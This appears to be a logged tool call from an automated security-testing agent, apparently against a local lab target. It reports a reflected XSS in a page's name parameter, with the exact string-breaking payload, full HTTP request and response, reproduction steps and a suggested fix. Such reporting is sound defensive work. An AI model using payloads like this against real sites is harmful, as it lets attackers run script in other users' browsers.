# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"响应原文包含: \u003cdiv class=\"solution-text\"\u003e\u003cscript\u003e var name = \"\";alert('XSS');//\"; document.write('Hello ' + name); \u003c/script\u003e\u003c/div\u003e; 黑名单仅过滤 'import', 未对 \" ; ' ( ) / 做处理。","parameter":"name","payload":"\";alert('XSS');//","reproduction":"1) GET /page?name=%22%3Balert%28%27XSS%27%29%3B%2F%2F 发送请求; 2) 响应体中 script 块变为 var name = \"\";alert('XSS');//\"; document.write('Hello ' + name);; 3) 浏览器解析时 alert('XSS') 立即执行, // 注释掉剩余代码。服务端判定依赖 phantomjs(check.js) 抓取 alert 值, 该容器因缺少 Qt offscreen 插件导致 phantomjs 崩溃而始终回显 Failed, 但以 QT_QPA_PLATFORM=phantom 手工运行同一页面输出 XSS, 证明脚本确实执行。","request":"GET /page?name=%22%3Balert%28%27XSS%27%29%3B%2F%2F HTTP/1.1\r\nHost: 127.0.0.1:32967\r\nUser-Agent: Mozilla/5.0\r\n\r\n","response":"HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\n\r\n\u003cdiv class=\"solution-text\"\u003e\u003cscript\u003e var name = \"\";alert('XSS');//\"; document.write('Hello ' + name); \u003c/script\u003e\u003c/div\u003e","severity":"high","solution":"对 name 进行 JS 上下文编码(如 JSON 序列化或转义引号、反斜杠、换行、\u003c/script\u003e), 或改用 data-* 属性 + textContent 渲染, 并移除 X-XSS-Protection: 0。","summary":"GET /page 的 name 参数被原样拼进 \u003cscript\u003e var name = \"%s\"; ... \u003c/script\u003e 的 JS 字符串中, 未做引号/分号转义, 攻击者可闭合字符串注入任意脚本并执行 (alert('XSS')), 页面还返回 X-XSS-Protection: 0。","target":"http://127.0.0.1:32967/page","title":"Reflected XSS in /page name parameter / 反射型 XSS","type":"xss"},"identifier":"report_xss_page"}
```

